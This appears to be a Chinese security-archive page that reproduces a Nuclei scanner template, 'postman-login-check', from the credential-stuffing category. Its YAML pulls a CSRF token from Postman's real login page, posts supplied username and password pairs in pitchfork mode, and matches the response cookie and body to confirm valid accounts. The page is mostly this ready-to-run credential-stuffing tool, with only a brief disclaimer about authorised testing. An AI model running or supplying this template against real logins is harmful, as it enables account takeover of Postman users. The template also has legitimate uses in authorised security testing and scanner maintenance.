---
title: 'postman-login-check: Postman Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Postman
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/postman-login-check.yaml
biupoc_url: https://poc.biu.life/ti/heBJtaaymXHutMweF44UICiMQ1gt81xor-OK_jnAJlCGFTDMJ99hiPGASWg8Fjp8_LvkBO32Nw
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# postman-login-check: Postman Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/heBJtaaymXHutMweF44UICiMQ1gt81xor-OK_jnAJlCGFTDMJ99hiPGASWg8Fjp8_LvkBO32Nw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Postman
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid postman account.

## PoC

```yaml
id: postman-login-check

info:
  name: Postman Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid postman account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 2
  tags: cloud,creds-stuffing,login-check,postman,vuln

self-contained: true

flow: |
  if (template["username"] && template["password"]) {
    http();
  }

http:
  - raw:
      - |
        GET https://identity.getpostman.com/login HTTP/1.1
        Host: identity.getpostman.com
        Referer: https://identity.getpostman.com/accounts
      - |
        POST https://identity.getpostman.com/login HTTP/1.1
        Host: identity.getpostman.com
        Content-Type: application/json;charset=UTF-8
        X-Csrf-Token: {{csrfToken}}
        Origin: https://identity.getpostman.com
        Referer: https://identity.getpostman.com/login

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork

    extractors:
      - type: xpath
        name: csrfToken
        part: body
        attribute: value
        internal: true
        xpath:
          - /html/body/div/div/div[1]/form/input

      - type: dsl
        dsl:
          - username
          - password
    matchers:
      - type: dsl
        dsl:
          - "contains(to_lower(header), 'set-cookie: getpostmanlogin=yes')"
          - "contains(to_lower(body), 'identity.postman.co/continue')"
          - "status_code==200"
        condition: and
# digest: 490a0046304402206204f4e92368f325f34185ffcf3e7121f9b3d87000055e33f26cd3898159c61e02204bc5d60fe9e2731f8c3a3104328986e243c557c4c9efb79c402dedc6ce5da3ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_postman-login-check-postman-login-check.yaml`](../../pocs/2025/2025_postman-login-check-postman-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/postman-login-check.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
